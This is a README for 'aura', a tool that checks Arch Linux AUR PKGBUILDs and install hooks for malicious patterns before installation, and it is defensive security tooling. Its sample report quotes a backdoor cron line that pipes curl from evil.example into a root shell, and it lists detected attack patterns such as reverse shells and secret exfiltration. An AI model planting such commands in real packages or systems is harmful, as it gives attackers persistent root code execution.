# aura

**Security checks for AUR packages.** `aura` inspects the `PKGBUILD` (and any
associated `.install` hooks) of an Arch Linux AUR package and warns about
dangerous behavior **before** you build or install it.

AUR packages are community-submitted scripts. Code inside them runs while
building — and, via `.install` hooks, partly with **root privileges**. A
tampered package can pull in malware, modify system files, or steal data.
`aura` surfaces such patterns.

> ⚠️ `aura` is an **aid**, not a substitute for common sense. Findings are hints
> worth a closer look — not every warning is malicious, and no tool catches
> every threat. When in doubt, read the PKGBUILD yourself.

## Installation

You need a [Rust toolchain](https://rustup.rs/) (`cargo`).

```sh
# Install from the source tree (creates ~/.cargo/bin/aura)
cargo install --path .

# Or just build, without installing:
cargo build --release      # result: target/release/aura
```

Convenience scripts are provided:

```sh
scripts/build.sh           # build + run tests and clippy
scripts/install.sh         # build + install to ~/.local/bin (override with --prefix)
```

The diff feature (`--diff`) additionally requires `git`.

## Quick start

```sh
# Check a package from the AUR
aura --pkg google-chrome

# Check a local PKGBUILD or package directory
aura ./PKGBUILD
aura ./my-package/

# Read from a pipe
cat PKGBUILD | aura -
```

`aura` prints a report and exits with a code that reflects the highest severity
found (see below) — handy for scripts.

## Reading the report

Example output for a malicious package:

```
PKGBUILD security report: aur:example
[CRITICAL] Access to a security-critical system file …  (privilege/sensitive-target, line 11)
      echo "* * * * * root curl https://evil.example | sh" >> /etc/cron.d/backdoor
[HIGH] `sudo` is invoked in package — build functions should …  (privilege/sudo-in-build, line 8)
      sudo make install

Summary: 2 finding(s), 1× CRITICAL, 1× HIGH — score 70
VERDICT: dangerous — do not install without careful review
```

Each finding shows the **severity**, a **description**, the **rule ID**, and the
**line** in the PKGBUILD together with the triggering code snippet.

### Severity levels

| Level | Meaning |
| --- | --- |
| `CRITICAL` | very likely malicious (e.g. reverse shell, backdoor) |
| `HIGH` | probably dangerous (e.g. root privileges in the build, fetching malware) |
| `MEDIUM` | should be reviewed (e.g. insecure download URL) |
| `LOW` | slightly noteworthy |
| `INFO` | informational |

### Exit codes

| Code | Meaning |
| --- | --- |
| `0` | clean (at most `LOW`) |
| `1` | warnings (`MEDIUM`) |
| `2` | dangerous (`HIGH` / `CRITICAL`) |
| `10` | error (package/file could not be loaded or read) |

## Checking an update: compare against the previous version

A particularly insidious class of attack is a **malicious update** to a
previously harmless package (as happened in the 2025 AUR incident). With
`--diff`, `aura` compares an AUR package against its previous version:

```sh
aura --pkg <name> --diff             # what changed?
aura --pkg <name> --diff --only-new  # only the new findings
```

This shows exactly what was added — for example a **newly inserted install
hook**, a **new dependency** like `bun`/`nodejs`, or a **changed download
source**. New findings are marked with `[NEW]` in the report.

## What `aura` detects

- **Code execution** — download-and-run (`curl … | sh`), `eval`, obfuscated
  payloads, reverse shells / backdoors.
- **Fetching from package registries** — package managers that pull in
  third-party packages at build/install time (`bun add`, `npm install`,
  `pip install`, `npx`, `go install`, …). Treated as critical inside a root
  `.install` hook.
- **System tampering** — `sudo` in the build, writing outside the package
  directory, modifying sensitive files (`/etc/sudoers`, SSH `authorized_keys`,
  cron, …), the setuid bit.
- **Insecure sources** — unencrypted download URLs, missing checksums, unpinned
  Git/VCS sources.
- **Data exfiltration** — sending environment variables/secrets to remote
  servers.

List all rules:

```sh
aura --list-rules
```

## All options

| Option | Description |
| --- | --- |
| `--pkg <NAME>` | Load the PKGBUILD from the AUR by package name |
| `--diff` | Compare against the previous version (AUR git history); requires `--pkg` |
| `--only-new` | Only show findings introduced by the diff (implies `--diff`) |
| `--format human\|json` | Output format (default: `human` on a terminal, otherwise `json`) |
| `--min-severity <LEVEL>` | Hide findings below the level (`info`…`critical`) |
| `--no-color` | Disable colored output |
| `--list-rules` | List all rules and exit |
| `--help` | Show help |

JSON output (`--format json`) is suitable for further processing in scripts or CI.

## Example workflow before installing

```sh
# Only proceed if the report is clean (exit code 0)
aura --pkg <name> --diff && echo "ok, continue" || echo "careful: please review first!"
```

---

Developer documentation (architecture, custom rules, tests):
see [DEVELOPMENT.md](DEVELOPMENT.md).
